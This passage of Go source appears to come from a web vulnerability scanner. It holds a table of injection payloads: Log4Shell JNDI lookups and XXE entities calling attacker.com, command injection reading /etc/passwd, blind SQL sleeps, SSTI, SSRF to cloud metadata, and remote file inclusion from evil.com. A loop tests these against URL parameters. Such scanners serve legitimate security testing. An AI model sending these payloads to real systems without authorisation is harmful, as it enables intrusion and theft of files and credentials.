		{"${${lower:j}ndi:ldap://attacker.com/a}", "${${lower:j}ndi:ldap://safe.com/a}", "Log4Shell - Obfuscated", "Log4Shell"},
		{"${jndi:dns://attacker.com}", "${jndi:dns://safe.com}", "Log4Shell - DNS", "Log4Shell"},
		{"${jndi:ldap://attacker.com:1389/a}", "${jndi:ldap://safe.com:1389/a}", "Log4Shell - Custom Port", "Log4Shell"},
		{"${${env:ENV_NAME:-j}ndi${env:ENV_NAME:-:}${env:ENV_NAME:-l}dap://attacker.com/a}", "${${env:ENV_NAME:-j}ndi${env:ENV_NAME:-:}${env:ENV_NAME:-l}dap://safe.com/a}", "Log4Shell - Environment", "Log4Shell"},
		
		// Command Injection Payloads
		{"; ls", "; echo", "Command Injection - Linux", "Command Injection"},
		{"| dir", "| echo", "Command Injection - Windows", "Command Injection"},
		{"$(whoami)", "$(echo test)", "Command Injection - Subshell", "Command Injection"},
		{"`whoami`", "`echo test`", "Command Injection - Backticks", "Command Injection"},
		{"|| whoami", "|| echo test", "Command Injection - OR Operator", "Command Injection"},
		{"&& whoami", "&& echo test", "Command Injection - AND Operator", "Command Injection"},
		{"%3B whoami", "%3B echo test", "Command Injection - URL Encoded", "Command Injection"},
		
		// Boolean Blind Payloads
		{"' AND SLEEP(5)--", "' AND SLEEP(0)--", "Time-Based Blind SQL", "Blind Injection"},
		{"' OR BENCHMARK(5000000,MD5('test'))--", "' OR 1=2--", "Heavy Query Blind SQL", "Blind Injection"},
		{"' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--", "' AND (SELECT * FROM (SELECT(SLEEP(0)))a)--", "MySQL Heavy Sleep", "Blind Injection"},
		{"' WAITFOR DELAY '0:0:5'--", "' WAITFOR DELAY '0:0:0'--", "MSSQL Time Delay", "Blind Injection"},
		{"' OR pg_sleep(5)--", "' OR pg_sleep(0)--", "PostgreSQL Sleep", "Blind Injection"},
		
		// LDAP Injection
		{"*)(uid=*))(|(uid=*", "*)(uid=invalid))(|(uid=*", "LDAP Injection - Basic", "LDAP Injection"},
		{"*)(|(uid=*", "*)(|(uid=invalid", "LDAP Injection - OR Condition", "LDAP Injection"},
		{"admin*)((|userPassword=*)", "admin*)((|userPassword=invalid)", "LDAP Injection - Auth Bypass", "LDAP Injection"},
		
		// XXE Payloads
		{"<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY test SYSTEM \"file:///etc/passwd\">]><root>&test;</root>", 
		 "<?xml version=\"1.0\"?><root>test</root>", "XXE - File Read", "XXE"},
		{"<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY test SYSTEM \"php://filter/read=convert.base64-encode/resource=/etc/passwd\">]><root>&test;</root>", 
		 "<?xml version=\"1.0\"?><root>test</root>", "XXE - PHP Filter", "XXE"},
		{"<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY test SYSTEM \"http://attacker.com/xxe\">]><root>&test;</root>", 
		 "<?xml version=\"1.0\"?><root>test</root>", "XXE - External Entity", "XXE"},
		
		// SSTI Payloads
		{"{{7*7}}", "{{7*8}}", "SSTI - Basic Template", "SSTI"},
		{"${7*7}", "${7*8}", "SSTI - Expression Language", "SSTI"},
		{"{{config}}", "{{7*8}}", "SSTI - Config Access", "SSTI"},
		{"{{self.__class__.__mro__}}", "{{7*8}}", "SSTI - Class Inheritance", "SSTI"},
		{"{{''.__class__.__mro__[2].__subclasses__()}}", "{{7*8}}", "SSTI - Subclass Access", "SSTI"},
		{"<%= 7*7 %>", "<%= 7*8 %>", "SSTI - ERB Ruby", "SSTI"},
		{"{{7*7}}", "{{7*8}}", "SSTI - Jinja2", "SSTI"},
		
		// CRLF Injection
		{"%0d%0aSet-Cookie:test=1", "%0d%0aX-Test:test", "CRLF Injection - Basic", "CRLF Injection"},
		{"%0d%0aSet-Cookie:%20test=1", "%0d%0aX-Test:%20test", "CRLF Injection - Headers", "CRLF Injection"},
		{"%0d%0a%0d%0a<script>alert(1)</script>", "%0d%0a%0d%0a<script>alert(0)</script>", "CRLF Injection - XSS", "CRLF Injection"},
		
		// Open Redirect
		{"https://evil.com", "https://safe.com", "Open Redirect - Full URL", "Open Redirect"},
		{"//evil.com", "//safe.com", "Open Redirect - Protocol Relative", "Open Redirect"},
		{"/\\evil.com", "/\\safe.com", "Open Redirect - Backslash", "Open Redirect"},
		{"https:evil.com", "https:safe.com", "Open Redirect - Missing Slashes", "Open Redirect"},
		
		// NoSQL Injection
		{"' || '1'=='1", "' || '1'=='2", "NoSQL Injection - MongoDB", "NoSQL Injection"},
		{"$ne: null", "$ne: invalid", "NoSQL Injection - Operator", "NoSQL Injection"},
		{"admin' || '1'=='1'//", "admin' || '1'=='2'//", "NoSQL Injection - Comment", "NoSQL Injection"},
		{"' || 1==1//", "' || 1==2//", "NoSQL Injection - Numeric", "NoSQL Injection"},
		
		// HTTP Header Injection
		{"%0d%0aX-Forwarded-For: 127.0.0.1", "%0d%0aX-Forwarded-For: 0.0.0.0", "Header Injection - XFF", "Header Injection"},
		{"%0d%0aHost: evil.com", "%0d%0aHost: safe.com", "Header Injection - Host", "Header Injection"},
		
		// OS Command Injection
		{"; cat /etc/passwd", "; echo test", "OS Command - Linux Read", "OS Command"},
		{"| type C:\\Windows\\win.ini", "| echo test", "OS Command - Windows Read", "OS Command"},
		{"`id`", "`echo test`", "OS Command - Backticks", "OS Command"},
		
		// Server-Side Request Forgery (SSRF)
		{"http://169.254.169.254/latest/meta-data/", "http://127.0.0.1/", "SSRF - AWS Metadata", "SSRF"},
		{"http://localhost:8080/admin", "http://127.0.0.1/", "SSRF - Localhost", "SSRF"},
		{"file:///etc/passwd", "http://127.0.0.1/", "SSRF - File Protocol", "SSRF"},
		
		// XML Injection
		{"<test>test</test>", "<test>invalid</test>", "XML Injection - Basic", "XML Injection"},
		{"<![CDATA[<script>alert(1)</script>]]>", "<![CDATA[<script>alert(0)</script>]]>", "XML Injection - CDATA", "XML Injection"},
		
		// Template Injection
		{"{{7*7}}", "{{7*8}}", "Template Injection - Generic", "Template Injection"},
		{"${7*7}", "${7*8}", "Template Injection - Freemarker", "Template Injection"},
		{"{{7*'7'}}", "{{7*'8'}}", "Template Injection - Twig", "Template Injection"},
		
		// LFI/RFI
		{"../../../../etc/passwd", "../../../../etc/hosts", "LFI - Local File Inclusion", "LFI"},
		{"http://evil.com/shell.php", "http://safe.com/test.txt", "RFI - Remote File Inclusion", "RFI"},
		{"php://filter/convert.base64-encode/resource=/etc/passwd", "php://filter/convert.base64-encode/resource=/etc/hosts", "LFI - PHP Filter", "LFI"},
		
		// HTTP Parameter Pollution
		{"param=value1&param=value2", "param=value1", "HPP - Duplicate Parameters", "HPP"},
		
		// Format String Attack
		{"%x%x%x%x", "test", "Format String - Memory Leak", "Format String"},
		{"%n", "test", "Format String - Write", "Format String"},
	}
		
	for _, payload := range payloads {
		// Apply delay if configured
		c.applyDelay()
		
		result, err := c.testBooleanCondition(urlStr, param, payload.truePayload, payload.falsePayload)
		if err != nil {
			if c.Verbose {
				fmt.Printf("[DEBUG] Error testing %s payload on %s: %v\n", payload.category, param, err)
			}
			continue
		}
		
		if result.Status == "VULNERABLE" {
			//  verbose output with more details
			if c.Verbose {
				// Use color codes if not disabled
				if !c.NoColor {
					fmt.Printf("\n\033[31m[!] ===== VULNERABILITY FOUND =====\033[0m\n")
					fmt.Printf("\033[33m[!] Category:\033[0m %s\n", payload.category)
					fmt.Printf("\033[33m[!] Description:\033[0m %s\n", payload.description)
					fmt.Printf("\033[33m[!] Parameter:\033[0m %s\n", param)
					fmt.Printf("\033[33m[!] URL:\033[0m %s\n", urlStr)
					fmt.Printf("\033[33m[!] True Payload:\033[0m %s\n", payload.truePayload)
					fmt.Printf("\033[33m[!] False Payload:\033[0m %s\n", payload.falsePayload)
					fmt.Printf("\033[33m[!] Response Difference:\033[0m %s\n", result.Condition)
					fmt.Printf("\033[31m[!] ================================\033[0m\n\n")
				} else {
					fmt.Printf("\n[!] ===== VULNERABILITY FOUND =====\n")
					fmt.Printf("[!] Category: %s\n", payload.category)
					fmt.Printf("[!] Description: %s\n", payload.description)
					fmt.Printf("[!] Parameter: %s\n", param)
					fmt.Printf("[!] URL: %s\n", urlStr)
					fmt.Printf("[!] True Payload: %s\n", payload.truePayload)
					fmt.Printf("[!] False Payload: %s\n", payload.falsePayload)
					fmt.Printf("[!] Response Difference: %s\n", result.Condition)
					fmt.Printf("[!] ================================\n\n")
				}
			}
			
			// Create detailed result with more metadata
			result.Condition = fmt.Sprintf("[%s] %s: %s", 
				payload.category, 
				payload.description, 
				result.Condition)
			result.Status = fmt.Sprintf("VULNERABLE - %s", payload.category)
			
			// Add additional metadata to result
			result.TrueResponse = fmt.Sprintf("Payload: %s", payload.truePayload)
			result.FalseResponse = fmt.Sprintf("Payload: %s", payload.falsePayload)
			
			// Append to results
			results = append(results, *result)
			
			// Write to findings file immediately if enabled
			if c.WriteFindings {
				c.appendToFindingsFile(urlStr, param, payload)
			}
			
			// Stop testing this parameter after finding critical vulnerabilities
			criticalCategories := []string{
				"SQL Injection", 
				"Command Injection", 
				"OS Command", 
				"Log4Shell",
				"RCE",
				"Code Injection",
			}
			
			isCritical := false
			for _, cat := range criticalCategories {
				if payload.category == cat {
					isCritical = true
					break
				}
			}
			
			if isCritical {
				if c.Verbose {
					if !c.NoColor {
						fmt.Printf("\033[31m[!] CRITICAL vulnerability found! Stopping further tests on parameter: %s\033[0m\n", param)
					} else {
						fmt.Printf("[!] CRITICAL vulnerability found! Stopping further tests on parameter: %s\n", param)
					}
				}
				break
			}
			
			// Add delay after finding vulnerability to avoid overwhelming the server
			if c.RequestDelay > 0 {
				time.Sleep(c.RequestDelay * 2) // Double delay after finding vulnerability
			}
			
		} else if c.Verbose {
			// Only show non-vulnerable tests in verbose mode with reduced noise
			if c.ShowAllTests {
				if !c.NoColor {
					fmt.Printf("\033[90m[*] Tested %s on %s: Not vulnerable\033[0m\n", payload.description, param)
				} else {
					fmt.Printf("[*] Tested %s on %s: Not vulnerable\n", payload.description, param)
				}
			}
		}

		var i = 0

		// Progress indicator for long-running tests
		if c.Verbose && len(payloads) > 20 {
			fmt.Printf("\r[*] Progress: %d/%d payloads tested on %s", i+1, len(payloads), param)
		}
	}
	
	// Summary for this parameter
	if len(results) > 0 && c.Verbose {
		fmt.Printf("\n[SUMMARY] Found %d vulnerabilities on parameter: %s\n", len(results), param)
		for i, res := range results {
			fmt.Printf("  %d. %s\n", i+1, res.Condition)
		}
		fmt.Println()
	}
	
	return results
}
